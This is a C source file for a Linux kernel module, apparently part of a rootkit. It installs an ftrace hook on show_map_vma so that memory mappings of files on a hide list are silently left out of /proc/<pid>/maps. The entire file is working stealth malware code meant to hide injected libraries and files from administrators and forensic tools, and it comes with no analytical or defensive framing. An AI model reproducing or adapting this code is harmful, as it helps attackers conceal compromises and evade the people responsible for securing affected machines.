#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_stat.h"
#include "../include/hiding_maps.h"

static void (*orig_show_map_vma)(struct seq_file *m, struct vm_area_struct *vma);

static notrace void hooked_show_map_vma(struct seq_file *m, struct vm_area_struct *vma)
{
    struct file *f;
    char *buf;

    if (likely(vma)) {
        f = vma->vm_file;
        if (f && f->f_path.dentry) {
            buf = __getname();
            if (buf) {
                char *p = d_path(&f->f_path, buf, PATH_MAX);
                if (!IS_ERR(p) && should_hide_path_kern(p)) {
                    __putname(buf);
                    return; /* skip this mapping line entirely */
                }
                __putname(buf);
            }
            /* buffer alloc failure: fail-open (print) — availability first */
        }
    }
    orig_show_map_vma(m, vma);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("show_map_vma", hooked_show_map_vma, &orig_show_map_vma),
};
#else
static struct ftrace_hook hooks[0];
#endif

notrace int hiding_maps_init(void) {
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_maps_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
